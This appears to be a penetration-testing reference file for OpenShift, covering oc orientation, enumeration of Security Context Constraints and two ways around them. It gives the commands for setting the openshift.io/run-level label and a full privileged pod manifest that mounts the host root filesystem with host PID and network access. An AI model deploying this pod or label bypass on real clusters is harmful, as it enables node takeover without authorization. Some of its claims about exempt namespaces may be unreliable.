
# Kubernetes OpenShift SCC — `oc` Orientation, SCC Enumeration and Bypass

Operator-provisioned tools used here: check `command -v oc`.
If a required tool is missing, hand back its exact prerequisite; workers do not install it
(`rules/core.md` §5). Other available branches may continue without claiming the missing coverage.

Scope/ROE and severity caveats: see `kubernetes-methodology`. File-specific:
OpenShift is standard Kubernetes with an SCC admission layer on top of RBAC and
its own CLI (`oc`, a superset of `kubectl`). Every standard K8s workload-attack and
network-policy-bypass technique applies unmodified.

Basic orientation:

```bash
oc login -u=<username> -p=<password> -s=<server>
oc login -s=<server> --token=<bearer_token>
oc whoami
oc projects                          # list accessible projects (= namespaces)
oc auth can-i --list                 # dump verbs the current identity holds
```

## Security Context Constraints (SCC)

SCC is OpenShift's analogue to Pod Security Standards / the deprecated PodSecurityPolicy. RBAC answers "can this identity perform this API action?"; SCC answers "is this pod spec permitted to run?" — both gates apply independently. SCC governs the pod's capability envelope (Linux capabilities, privilege mode, SELinux context, volume types, UID/GID ranges, host namespace access); a pod spec beyond the bound SCC is rejected at admission with `Forbidden`.

Every pod runs under exactly one SCC. The SCC applied is recorded in an
annotation on the live pod object:

```bash
oc get pod <pod-name> -o yaml | grep 'openshift.io/scc'
# openshift.io/scc: restricted
```

To enumerate the cluster's full SCC inventory and inspect individual
policies:

```bash
oc get scc
oc describe scc <name>
oc auth can-i --list | grep securitycontextconstraints
```

OpenShift ships several built-in SCC profiles. `restricted` and `restricted-v2` are the strictest and the default for all authenticated users — they forbid privilege mode, root UID, host namespace access, and most Linux capabilities. `anyuid` allows arbitrary UID (not privilege mode). `privileged` removes all restrictions — effectively root on the node. `hostaccess` allows mounting arbitrary host directories and host networking without full privilege mode. `hostnetwork` and `hostnetwork-v2` allow host network/port binding. `nonroot` and `nonroot-v2` require a non-zero UID. When a user or ServiceAccount has access to multiple SCCs, OpenShift automatically selects the most permissive one that satisfies the pod spec's requested security context.

To discover which SCC grants a given ServiceAccount has been extended:

```bash
oc adm policy who-can use scc privileged
oc adm policy who-can use scc anyuid
```

These queries return every user, group, and ServiceAccount holding `use` on the named SCC — the quickest way to find over-privileged SAs. To check what the current identity can use:

```bash
oc auth can-i use scc privileged
oc auth can-i use scc anyuid
```

## SCC Bypass

**The `openshift.io/run-level` label.** Setting this label on a namespace tells the OpenShift admission controller to skip SCC enforcement entirely for all pods created in that namespace, regardless of what SCC the creating ServiceAccount holds. This is a cluster-level behavior that cannot be disabled in OpenShift configuration — only a third-party admission controller such as OPA Gatekeeper can prevent the label from being set. Prerequisites: ability to create or patch a namespace, and to create pods in it:

```bash
oc auth can-i create namespaces
oc auth can-i patch namespaces
```

To add the label to an existing namespace:

```bash
oc label ns <target-namespace> openshift.io/run-level=0
```

To create a new namespace with the label in place from the start:

```yaml
apiVersion: v1
kind: Namespace
metadata:
  name: evil
  labels:
    openshift.io/run-level: "0"
```

Once the label is present, pods created in the namespace carry no `openshift.io/scc` annotation. A pod spec that would be rejected anywhere else in the cluster deploys:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: evilpod
  labels:
    kubernetes.io/hostname: evilpod
spec:
  hostNetwork: true
  hostPID: true
  hostIPC: true
  containers:
    - name: evil
      image: <image>
      imagePullPolicy: IfNotPresent
      securityContext:
        privileged: true
        allowPrivilegeEscalation: true
      resources:
        limits:
          memory: 200Mi
        requests:
          cpu: 30m
          memory: 100Mi
      volumeMounts:
        - name: hostrootfs
          mountPath: /mnt
  volumes:
    - name: hostrootfs
      hostPath:
        path: /
```

To inventory which namespaces already carry the label — for spotting existing bypass opportunities and detecting prior misuse:

```bash
oc get project -o yaml | grep 'run-level' -B5
```

**Built-in privileged namespaces.** Several default OpenShift namespaces are excluded from SCC enforcement — pods deployed into them are never SCC-gated regardless of cluster version or configuration:

- `default`
- `kube-system`
- `kube-public`
- `openshift-node`
- `openshift-infra`
- `openshift`

If the current identity can create pods in any of these namespaces, a fully privileged pod can be deployed there with no SCC obstacle. Permission check:

```bash
oc auth can-i create pods -n kube-system
oc auth can-i create pods -n openshift-infra
```

## Next steps

- Missing-ServiceAccount inheritance, Tekton pipeline-SA and Jenkins build-pod escalation → `references/openshift-escalation.md`
- Standard K8s workload attacks (pod breakout, hostPID/hostNetwork, kubelet API, node escape) that apply on OpenShift → `references/exposure-in-pod.md`, `references/node-escape-postex.md`
- K8s-native admission-control bypass (PSS, OPA Gatekeeper, Kyverno — the latter can restrict `openshift.io/run-level`) → `references/policy-bypass.md`
